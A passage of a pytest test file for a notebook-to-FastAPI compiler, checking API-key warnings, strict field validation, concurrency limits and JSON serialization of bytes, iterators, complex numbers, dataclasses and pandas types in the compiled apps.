        f"import sys; sys.path.insert(0, {str(PROJECT_ROOT)!r}); "
        "from backend.compiler import compile_notebook; "
        f"compile_notebook({str(notebook_path)!r}, 'generated')"
    )
    compiled = subprocess.run(
        [sys.executable, "-c", compile_script], cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )
    assert compiled.returncode == 0, compiled.stdout + compiled.stderr

    def run_app(extra_env):
        env = {k: v for k, v in os.environ.items() if not k.startswith("NOTEBOOK_API_")}
        env["NOTEBOOK_API_REQUIRE_EXPLICIT_ORIGINS"] = "0"
        env.update(extra_env)
        env["PYTHONPATH"] = f"{PROJECT_ROOT}{os.pathsep}{workdir}"
        probe = (
            "from fastapi.testclient import TestClient\n"
            "from generated.app import app\n"
            "print('STATUS', TestClient(app).get('/auth/status').json()['using_default_api_key'])\n"
        )
        return subprocess.run(
            [sys.executable, "-W", "ignore", "-c", probe],
            cwd=str(workdir), capture_output=True, text=True, timeout=60, env=env,
        )

    # No key configured: starts, warns, and says so from /auth/status.
    default = run_app({})
    assert default.returncode == 0, default.stdout + default.stderr
    assert "STATUS True" in default.stdout
    assert "built-in default API key" in default.stderr

    # A real key: no warning, flag false.
    custom = run_app({"NOTEBOOK_API_KEY": "s3cret"})
    assert "STATUS False" in custom.stdout
    assert "built-in default API key" not in custom.stderr

    # The default key still listed alongside a real one (rotation) is flagged.
    rotating = run_app({"NOTEBOOK_API_KEY": "s3cret,notebook-to-api-dev-key"})
    assert "STATUS True" in rotating.stdout

    # REQUIRE_CUSTOM_KEY: a hard stop without a real key ...
    refused = run_app({"NOTEBOOK_API_REQUIRE_CUSTOM_KEY": "true"})
    assert refused.returncode != 0
    assert "NOTEBOOK_API_REQUIRE_CUSTOM_KEY is set" in refused.stderr
    # ... and fine with one.
    allowed = run_app({"NOTEBOOK_API_REQUIRE_CUSTOM_KEY": "true", "NOTEBOOK_API_KEY": "s3cret"})
    assert allowed.returncode == 0, allowed.stderr
    assert "STATUS False" in allowed.stdout


def test_compiled_app_can_reject_undeclared_request_fields(tmp_path):
    """Confirmed before this: a request with a misspelled parameter
    ({"treshold": 9}) was accepted, the extra silently dropped, and the
    function run with that parameter's default -- a plausible-looking wrong
    answer. NOTEBOOK_API_STRICT_FIELDS=true now answers 422 instead."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def scale(threshold: float = 0.5, n: int = 1) -> float:\n    return threshold * n\n\n"
                    "def nothing() -> int:\n    return 1\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    compile_script = (
        f"import sys; sys.path.insert(0, {str(PROJECT_ROOT)!r}); "
        "from backend.compiler import compile_notebook; "
        f"compile_notebook({str(notebook_path)!r}, 'generated')"
    )
    compiled = subprocess.run(
        [sys.executable, "-c", compile_script], cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )
    assert compiled.returncode == 0, compiled.stdout + compiled.stderr

    def run_app(extra_env):
        env = {k: v for k, v in os.environ.items() if not k.startswith("NOTEBOOK_API_")}
        env["NOTEBOOK_API_REQUIRE_EXPLICIT_ORIGINS"] = "0"
        env.update(extra_env)
        env["PYTHONPATH"] = f"{PROJECT_ROOT}{os.pathsep}{workdir}"
        probe = (
            "import json\n"
            "from fastapi.testclient import TestClient\n"
            "from generated.app import app\n"
            "c = TestClient(app); H = {'X-API-Key': 'notebook-to-api-dev-key'}\n"
            "typo = c.post('/scale', json={'treshold': 9}, headers=H)\n"
            "good = c.post('/scale', json={'threshold': 2, 'n': 3}, headers=H)\n"
            "empty = c.post('/nothing', json={'x': 1}, headers=H)\n"
            "print(json.dumps([typo.status_code, typo.json(), good.json(), empty.status_code]))\n"
        )
        result = subprocess.run(
            [sys.executable, "-W", "ignore", "-c", probe],
            cwd=str(workdir), capture_output=True, text=True, timeout=60, env=env,
        )
        assert result.returncode == 0, result.stdout + result.stderr
        return json.loads(result.stdout.strip().splitlines()[-1])

    # Default: unchanged behavior -- the extra is dropped, the default used.
    typo_status, typo_body, good_body, empty_status = run_app({})
    assert (typo_status, typo_body, good_body, empty_status) == (200, {"result": 0.5}, {"result": 6.0}, 200)

    # Strict: undeclared fields are a 422 -- including on a no-parameter endpoint.
    typo_status, typo_body, good_body, empty_status = run_app({"NOTEBOOK_API_STRICT_FIELDS": "true"})
    assert typo_status == 422
    assert typo_body["detail"][0]["type"] == "extra_forbidden"
    assert typo_body["detail"][0]["loc"] == ["body", "treshold"]
    assert good_body == {"result": 6.0}
    assert empty_status == 422


def test_compiled_app_can_limit_concurrent_notebook_calls(tmp_path):
    """Notebook code is rarely written for concurrency, yet every sync call
    ran in a thread pool with no cap. NOTEBOOK_API_MAX_CONCURRENT_CALLS=1
    serializes every call (and background task); unset keeps the old,
    unlimited behavior."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import threading, time\n"
                    "_lock = threading.Lock()\n"
                    "_running = 0\n"
                    "PEAK = 0\n\n"
                    "def _work(seconds):\n"
                    "    global _running, PEAK\n"
                    "    with _lock:\n"
                    "        _running += 1\n"
                    "        PEAK = max(PEAK, _running)\n"
                    "    time.sleep(seconds)\n"
                    "    with _lock:\n"
                    "        _running -= 1\n\n"
                    "def slow(n: int) -> int:\n    _work(0.3)\n    return n\n\n"
                    "# notebook-to-api: background\n"
                    "def train(n: int) -> int:\n    _work(0.3)\n    return n\n\n"
                    "def peak() -> int:\n    return PEAK\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    compile_script = (
        f"import sys; sys.path.insert(0, {str(PROJECT_ROOT)!r}); "
        "from backend.compiler import compile_notebook; "
        f"compile_notebook({str(notebook_path)!r}, 'generated')"
    )
    compiled = subprocess.run(
        [sys.executable, "-c", compile_script], cwd=str(workdir), capture_output=True, text=True, timeout=60,
    )
    assert compiled.returncode == 0, compiled.stdout + compiled.stderr

    def peak_concurrency(extra_env):
        env = {k: v for k, v in os.environ.items() if not k.startswith("NOTEBOOK_API_")}
        env["NOTEBOOK_API_REQUIRE_EXPLICIT_ORIGINS"] = "0"
        env["NOTEBOOK_API_ISOLATE_EXECUTION"] = "0"  # the counter lives in this process
        env.update(extra_env)
        env["PYTHONPATH"] = f"{PROJECT_ROOT}{os.pathsep}{workdir}"
        probe = (
            "import time\n"
            "from concurrent.futures import ThreadPoolExecutor\n"
            "from fastapi.testclient import TestClient\n"
            "from generated.app import app\n"
            "H = {'X-API-Key': 'notebook-to-api-dev-key'}\n"
            "with TestClient(app) as c:\n"
            "    with ThreadPoolExecutor(4) as pool:\n"
            "        results = list(pool.map(lambda n: c.post('/slow', json={'n': n}, headers=H).status_code, range(4)))\n"
            "    assert results == [200] * 4, results\n"
            "    ids = [c.post('/train', json={'n': n}, headers=H).json()['task_id'] for n in range(3)]\n"
            "    deadline = time.time() + 20\n"
            "    while any(c.get('/tasks/' + i, headers=H).json()['status'] == 'processing' for i in ids):\n"
            "        assert time.time() < deadline, 'tasks never finished'\n"
            "        time.sleep(0.05)\n"
            "    print('PEAK', c.post('/peak', json={}, headers=H).json()['result'])\n"
        )
        result = subprocess.run(
            [sys.executable, "-W", "ignore", "-c", probe],
            cwd=str(workdir), capture_output=True, text=True, timeout=90, env=env,
        )
        assert result.returncode == 0, result.stdout + result.stderr
        return int(result.stdout.split("PEAK")[-1].split()[0])

    assert peak_concurrency({}) > 1
    assert peak_concurrency({"NOTEBOOK_API_MAX_CONCURRENT_CALLS": "1"}) == 1
    assert peak_concurrency({"NOTEBOOK_API_MAX_CONCURRENT_CALLS": "2"}) == 2


def test_startup_warning_lines_describe_each_kind_of_startup_problem():
    from backend.inspector import startup_warning_lines

    data = {
        "unrecognized_directives": [{"directive": "cahce", "line": "# notebook-to-api: cahce 5"}],
        "cells_with_errors": [{"cell": 2, "line": 1, "error": "NameError", "message": "name 'x' is not defined"}],
        "import_time_hazards": [
            {"kind": "file_read", "call": "pd.read_csv", "path": "sales.csv", "cell": 1, "line": 2},
            {"kind": "input", "call": "input", "path": None, "cell": 3, "line": 4},
        ],
    }

    assert startup_warning_lines(data) == [
        "Ignored directive: # notebook-to-api: cahce 5",
        "Cell 2 raised NameError when last run (name 'x' is not defined) -- it runs again when the app starts",
        "Cell 1, line 2: pd.read_csv('sales.csv') reads a data file the compiled app won't ship -- the app will fail on startup",
        "Cell 3, line 4: input() waits on stdin, which the compiled app doesn't have -- the app will fail on startup",
    ]
    assert startup_warning_lines({}) == []


def test_with_jupyter_prelude_keeps_future_imports_first():
    from backend.compiler import _with_jupyter_prelude

    # No stubs needed -> the code is returned unchanged.
    plain = "from __future__ import annotations\nx = 1\n"
    assert _with_jupyter_prelude(plain) == plain

    # Nothing before the code: stubs go on top.
    top = _with_jupyter_prelude("display(1)\n")
    assert top.startswith("# Jupyter built-ins") and top.endswith("display(1)\n")

    # After a docstring and several future imports, but before everything else.
    code = '"""Doc."""\nfrom __future__ import annotations\nfrom __future__ import division\ndisplay(1)\nx = 1\n'
    result = _with_jupyter_prelude(code)
    lines = result.split("\n")
    assert lines[:3] == ['"""Doc."""', "from __future__ import annotations", "from __future__ import division"]
    assert result.index("def display(") < result.index("display(1)\nx = 1")
    compile(result, "<runtime>", "exec")  # a future import after other code would be a SyntaxError

    # Unparseable code is left alone.
    assert _with_jupyter_prelude("def broken(:\n") == "def broken(:\n"


def test_compiler_pipeline_future_import_notebooks_can_use_display_and_get_ipython(tmp_path):
    """Confirmed before this: the stubs were skipped for any notebook using
    `from __future__`, so a top-level display(...) still crashed the app."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {
                    "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                    "source": (
                        '"""Analysis notebook."""\n'
                        "from __future__ import annotations\n"
                        "FACTOR = 3\n"
                        "display(FACTOR)\n"
                        "NOT_IN_JUPYTER = get_ipython() is None\n"
                    ),
                },
                {
                    "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                    "source": (
                        "def scale(x: int) -> int:\n    return x * FACTOR\n\n"
                        "def outside() -> bool:\n    return NOT_IN_JUPYTER\n"
                    ),
                },
            ],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/scale", json={{"x": 2}}, headers=headers).json() == {{"result": 6}}
assert client.post("/outside", json={{}}, headers=headers).json() == {{"result": True}}
print("FUTURE_IMPORT_STUBS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "FUTURE_IMPORT_STUBS_E2E_OK" in proc.stdout


def test_compiler_pipeline_bytes_buffers_and_non_string_dict_keys_are_plain_json(tmp_path):
    """Confirmed before this: returning binary bytes (an image, a PDF) was a
    500 "utf-8 codec can't decode", an io.BytesIO came back as a silent `{}`,
    and a dict keyed by tuples crashed the encoder."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import io\n"
                    "def png(n: int):\n    return b'\\x89PNG\\r\\n\\x1a\\n' + b'\\x00' * 4\n\n"
                    "def pdf(n: int):\n    return b'%PDF-1.4\\xff'\n\n"
                    "def text(n: int):\n    return b'hello'\n\n"
                    "def raw(n: int):\n    return bytearray(b'\\xff\\xfe')\n\n"
                    "def buffer(n: int):\n    b = io.BytesIO()\n    b.write(b'\\xff\\xfe\\x00')\n    return b\n\n"
                    "def text_buffer(n: int):\n    s = io.StringIO()\n    s.write('abc')\n    return s\n\n"
                    "def pair_keys(n: int):\n    return {(1, 2): 'a', 3: 'b', None: 'c', 'k': 'd'}\n\n"
                    "def nested(n: int):\n    return {'blob': b'\\xff\\x00', 'ok': 1}\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import base64
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 1}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

def decode(uri, mime):
    prefix = "data:" + mime + ";base64,"
    assert uri.startswith(prefix), uri
    return base64.b64decode(uri[len(prefix):])

assert decode(call("png"), "image/png") == b"\\x89PNG\\r\\n\\x1a\\n\\x00\\x00\\x00\\x00"
assert decode(call("pdf"), "application/pdf") == b"%PDF-1.4\\xff"
assert call("text") == "hello"  # valid UTF-8 stays text, as before
assert decode(call("raw"), "application/octet-stream") == b"\\xff\\xfe"
assert decode(call("buffer"), "application/octet-stream") == b"\\xff\\xfe\\x00"
assert call("text_buffer") == "abc"
assert call("pair_keys") == {{"(1, 2)": "a", "3": "b", "null": "c", "k": "d"}}
nested = call("nested")
assert decode(nested["blob"], "application/octet-stream") == b"\\xff\\x00" and nested["ok"] == 1
print("BYTES_JSON_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "BYTES_JSON_E2E_OK" in proc.stdout


def test_compiler_pipeline_generators_and_lazy_iterators_are_plain_json(tmp_path):
    """Confirmed before this: returning map/filter/zip/dict views/itertools
    objects was a 500 "not iterable"/"vars() argument", and a generator
    (a function using `yield`) skipped _json_safe, so NaN, bytes or a nested
    generator inside it crashed serialization."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import itertools\n"
                    "def gen(n: int):\n    for i in range(n):\n        yield float('nan') if i == 1 else i\n\n"
                    "def mapped(n: int):\n    return map(lambda x: x * 2, range(n))\n\n"
                    "def filtered(n: int):\n    return filter(None, [0, 1, 2])\n\n"
                    "def zipped(n: int):\n    return zip(['a', 'b'], [1, 2])\n\n"
                    "def values(n: int):\n    return {'a': 1, 'b': float('inf')}.values()\n\n"
                    "def keys(n: int):\n    return {'a': 1, 'b': 2}.keys()\n\n"
                    "def chained(n: int):\n    return itertools.chain([1], (x for x in [b'\\xff']))\n\n"
                    "def nested(n: int):\n    return {'rows': (i for i in range(n)), 'pairs': enumerate('ab')}\n\n"
                    "def empty(n: int):\n    return iter([])\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 3}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("gen") == [0, None, 2]
assert call("mapped") == [0, 2, 4]
assert call("filtered") == [1, 2]
assert call("zipped") == [["a", 1], ["b", 2]]
assert call("values") == [1, None]
assert call("keys") == ["a", "b"]
assert call("chained") == [1, "data:application/octet-stream;base64,/w=="]
assert call("nested") == {{"rows": [0, 1, 2], "pairs": [[0, "a"], [1, "b"]]}}
assert call("empty") == []
print("ITERATOR_JSON_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ITERATOR_JSON_E2E_OK" in proc.stdout


def test_compiler_pipeline_complex_numbers_and_fractions_are_plain_json(tmp_path):
    """Confirmed before this: returning a complex number (an FFT bin, a
    polynomial root) or a fractions.Fraction was a 500 "not
    JSON-serializable", and a numpy complex array crashed the same way."""
    pytest.importorskip("numpy")
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "from fractions import Fraction\n"
                    "import numpy as np\n"
                    "def poly_root(n: int):\n    return complex(1, -2)\n\n"
                    "def bad(n: int):\n    return complex(float('nan'), 1)\n\n"
                    "def ratio(n: int):\n    return Fraction(1, 4)\n\n"
                    "def spectrum(n: int):\n    return np.fft.fft([1.0, 0.0])\n\n"
                    "def scalar(n: int):\n    return np.complex128(3 + 4j)\n\n"
                    "def nested(n: int):\n    return {'z': [1j], 'f': Fraction(3, 2)}\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 1}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("poly_root") == {{"real": 1.0, "imag": -2.0}}
assert call("bad") == {{"real": None, "imag": 1.0}}
assert call("ratio") == 0.25
assert call("spectrum") == [{{"real": 1.0, "imag": 0.0}}, {{"real": 1.0, "imag": 0.0}}]
assert call("scalar") == {{"real": 3.0, "imag": 4.0}}
assert call("nested") == {{"z": [{{"real": 0.0, "imag": 1.0}}], "f": 1.5}}
print("COMPLEX_JSON_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "COMPLEX_JSON_E2E_OK" in proc.stdout


def test_compiler_pipeline_dataclass_and_plain_object_fields_are_normalized(tmp_path):
    """Confirmed before this: a dataclass or plain object whose fields held
    bytes, a complex number or a generator was a 500, because those fields
    reached the encoder without the normalization a bare value gets."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import dataclasses, enum\n"
                    "from pydantic import BaseModel\n"
                    "@dataclasses.dataclass\nclass Result:\n    z: complex\n    blob: bytes\n    rows: object\n\n"
                    "class Plain:\n    def __init__(self):\n        self.score = float('nan')\n        self.raw = b'\\xff'\n        self.inner = Result(2j, b'ok', [])\n\n"
                    "class Color(enum.Enum):\n    RED = 'red'\n\n"
                    "class Model(BaseModel):\n    x: int\n\n"
                    "def dc(n: int):\n    return Result(1j, b'\\xff', (i for i in range(n)))\n\n"
                    "def plain(n: int):\n    return Plain()\n\n"
                    "def mixed(n: int):\n    return {'c': Color.RED, 'm': Model(x=n), 'items': [Result(0j, b'a', None)]}\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 2}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

blob = "data:application/octet-stream;base64,/w=="
assert call("dc") == {{"z": {{"real": 0.0, "imag": 1.0}}, "blob": blob, "rows": [0, 1]}}
assert call("plain") == {{
    "score": None, "raw": blob,
    "inner": {{"z": {{"real": 0.0, "imag": 2.0}}, "blob": "ok", "rows": []}},
}}
# Enum members and pydantic models keep the encoder's own handling.
assert call("mixed") == {{
    "c": "red", "m": {{"x": 2}},
    "items": [{{"z": {{"real": 0.0, "imag": 0.0}}, "blob": "a", "rows": None}}],
}}
print("OBJECT_FIELDS_JSON_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OBJECT_FIELDS_JSON_E2E_OK" in proc.stdout


def test_compiler_pipeline_var_args_functions_get_a_list_field_spread_into_the_call(tmp_path):
    """Confirmed before this: a notebook function taking *args got no
    endpoint at all (POST returned 404). Its extra positional values now
    arrive as a JSON list, validated against the *args annotation."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def total(*values):\n    return sum(values)\n\n"
                    "def mixed(a: int, *rest: int, scale: int = 1, **opts):\n"
                    "    return {'a': a, 'rest': [r * scale for r in rest], 'opts': opts}\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(name, body):
    return client.post("/" + name, json=body, headers=headers)

assert post("total", {{"values": [1, 2, 3]}}).json()["result"] == 6
assert post("total", {{}}).json()["result"] == 0  # *args may be omitted
r = post("mixed", {{"a": 1, "rest": [2, 3], "scale": 10, "opts": {{"k": "v"}}}})
assert r.json()["result"] == {{"a": 1, "rest": [20, 30], "opts": {{"k": "v"}}}}, r.text
assert post("mixed", {{"a": 1, "rest": ["x"]}}).status_code == 422
assert post("total", {{"values": 5}}).status_code == 422
schema = app.openapi()["components"]["schemas"]
assert any(s.get("properties", {{}}).get("rest", {{}}).get("type") == "array" for s in schema.values())
print("VAR_ARGS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "VAR_ARGS_E2E_OK" in proc.stdout


def test_compiler_pipeline_async_generator_functions_return_their_items_as_a_list(tmp_path):
    """Confirmed before this: an `async def` notebook function that yields
    was a 500 "object async_generator can't be used in 'await' expression",
    on both a regular endpoint and a background task."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import asyncio\n"
                    "async def stream(n: int):\n"
                    "    for i in range(n):\n        await asyncio.sleep(0)\n"
                    "        yield float('nan') if i == 1 else i\n\n"
                    "async def broken(n: int):\n    yield 1\n    raise ValueError('bad row')\n\n"
                    "async def plain(n: int):\n    return n * 2\n\n"
                    "async def train_stream(n: int):\n    for i in range(n):\n        yield i * 10\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(name):
    return client.post("/" + name, json={{"n": 3}}, headers=headers)

r = post("stream")
assert r.status_code == 200 and r.json()["result"] == [0, None, 2], r.text
r = post("broken")
assert r.status_code == 500 and "bad row" in r.text, r.text
assert post("plain").json()["result"] == 6  # plain coroutines unchanged

task_id = post("train_stream").json()["task_id"]
for _ in range(50):
    task = client.get("/tasks/" + task_id, headers=headers).json()
    if task["status"] != "processing":
        break
    time.sleep(0.05)
assert task["status"] == "completed" and task["result"] == [0, 10, 20], task
print("ASYNC_GEN_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ASYNC_GEN_E2E_OK" in proc.stdout


def test_compiler_pipeline_lists_and_dicts_of_arrays_and_frames_are_rebuilt(tmp_path):
    """Confirmed before this: List[np.ndarray], `*arrays: np.ndarray` and
    Dict[str, pd.DataFrame] parameters reached the function as plain JSON
    lists/dicts, so `arr.sum()` / `df.columns` was a 500 AttributeError."""
    pytest.importorskip("numpy")
    pytest.importorskip("pandas")
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import numpy as np\nimport pandas as pd\nfrom typing import Dict, List, Optional\n"
                    "def shapes(xs: List[np.ndarray]):\n    return [list(x.shape) for x in xs]\n\n"
                    "def sums(*arrays: np.ndarray):\n    return [float(a.sum()) for a in arrays]\n\n"
                    "def widths(frames: Dict[str, pd.DataFrame]):\n    return {k: len(f.columns) for k, f in frames.items()}\n\n"
                    "def maybe(xs: Optional[list[pd.Series]] = None):\n    return None if xs is None else [float(s.mean()) for s in xs]\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(name, body):
    return client.post("/" + name, json=body, headers=headers)

def result(name, body):
    r = post(name, body)
    assert r.status_code == 200, (name, r.text)
    return r.json()["result"]

assert result("shapes", {{"xs": [[1, 2, 3], [[1], [2]]]}}) == [[3], [2, 1]]
assert result("sums", {{"arrays": [[1, 2], [3]]}}) == [3.0, 3.0]
assert result("sums", {{}}) == []
assert result("widths", {{"frames": {{"a": {{"x": [1], "y": [2]}}, "b": [{{"z": 1}}]}}}}) == {{"a": 2, "b": 1}}
assert result("maybe", {{"xs": [[1, 3]]}}) == [2.0]
assert result("maybe", {{}}) is None
assert post("shapes", {{"xs": 5}}).status_code == 422
assert post("shapes", {{"xs": None}}).status_code == 422  # not Optional
print("ARRAY_CONTAINERS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ARRAY_CONTAINERS_E2E_OK" in proc.stdout


def test_compiler_pipeline_pandas_periods_intervals_and_datetime_keys_are_plain_json(tmp_path):
    """Confirmed before this: a returned pd.Period came back as a silent `{}`,
    a pd.Interval (every pd.cut bin) was a 500, and a time-indexed Series
    had '2024-01-01 00:00:00' keys while its datetime values were ISO."""
    pytest.importorskip("pandas")
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import pandas as pd\n"
                    "def month(n: int):\n    return pd.Period('2024-01', freq='M')\n\n"
                    "def months(n: int):\n    return pd.period_range('2024-01', periods=2, freq='M')\n\n"
                    "def interval(n: int):\n    return pd.Interval(0, 1.5)\n\n"
                    "def bins(n: int):\n    return pd.cut([1, 5], bins=[0, 2, 6])\n\n"
                    "def counts(n: int):\n    return pd.Series([1, 2], index=pd.date_range('2024-01-01', periods=2))\n\n"
                    "def by_month(n: int):\n    return pd.Series([3], index=pd.period_range('2024-01', periods=1, freq='M'))\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

